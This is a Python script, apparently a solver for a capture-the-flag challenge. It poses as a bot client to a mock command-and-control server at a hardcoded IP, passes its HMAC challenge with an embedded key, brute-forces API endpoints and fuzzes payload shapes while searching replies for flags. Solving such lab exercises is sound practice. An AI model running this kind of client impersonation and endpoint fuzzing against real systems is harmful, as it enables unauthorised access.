#!/usr/bin/env python3
import hashlib, hmac, json, re, subprocess, time
C = 'http://89.108.116.126:8104'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0'
KEY = bytes.fromhex('584453851f29430a4b3310a1287c59549e37d4ceb305a50b685515d2ef62bc10')
FLAG = re.compile(r'CTF365\{[^}]{1,200}\}')

def req(method, path, obj=None, token=None):
    cmd = ['curl', '-sS', '--compressed', '-m', '15', '-A', UA, '-X', method, C + path, '-H', 'Accept: application/json,*/*']
    if token: cmd += ['-H', 'Authorization: Bearer ' + token]
    if obj is not None: cmd += ['-H', 'Content-Type: application/json', '-d', json.dumps(obj)]
    return subprocess.run(cmd, capture_output=True, text=True, errors='replace').stdout

reg = json.loads(req('POST', '/api/register', {'bot_id': 'tb01'}))
ch = reg['challenge']
auth = json.loads(req('POST', '/api/auth', {'bot_id': 'tb01', 'challenge': ch,
                  'response': hmac.new(KEY, bytes.fromhex(ch), hashlib.sha256).hexdigest()}))
tok = auth['session_token']
paths = ['/api/commands', '/api/task', '/api/tasks', '/api/poll', '/api/beacon', '/api/checkin',
         '/api/agent', '/api/bot', '/api/bot/tb01', '/api/v1/command', '/api/cmd', '/api/queue',
         '/api/jobs', '/api/work', '/api/fetch', '/api/get_command', '/api/next']
for p in paths:
    for method in ('GET', 'POST'):
        o = req(method, p, obj={'bot_id': 'tb01'} if method == 'POST' else None, token=tok)
        if 'Resource not found' not in o and '405' not in o and '404' not in o:
            print(f'{method} {p} -> {o[:250]}')
            for m in FLAG.finditer(o): print('!!! ФЛАГ:', m.group(0))
    time.sleep(0.3)
print('--- перебор путей завершён ---')
# форма payload для /api/data и /api/result
shapes = [
    {'bot_id': 'tb01', 'data': {'status': 'success'}},
    {'bot_id': 'tb01', 'type': 'finance', 'data': {}},
    {'bot_id': 'tb01', 'cmd_id': '0x42', 'result': 'ACK'},
    {'bot_id': 'tb01', 'cmd_id': '0x42', 'status': 'success', 'message': 'ACK'},
    {'bot_id': 'tb01', 'command': '0x42', 'output': 'ACK'},
    {'session_token': tok, 'bot_id': 'tb01', 'data': 'ACK'},
]
for s in shapes:
    for p in ('/api/data', '/api/result'):
        o = req('POST', p, obj=s, token=tok)
        if 'Invalid payload' not in o:
            print(f'POST {p} {json.dumps(s)[:80]} -> {o[:250]}')
            for m in FLAG.finditer(o): print('!!! ФЛАГ:', m.group(0))
    time.sleep(0.3)
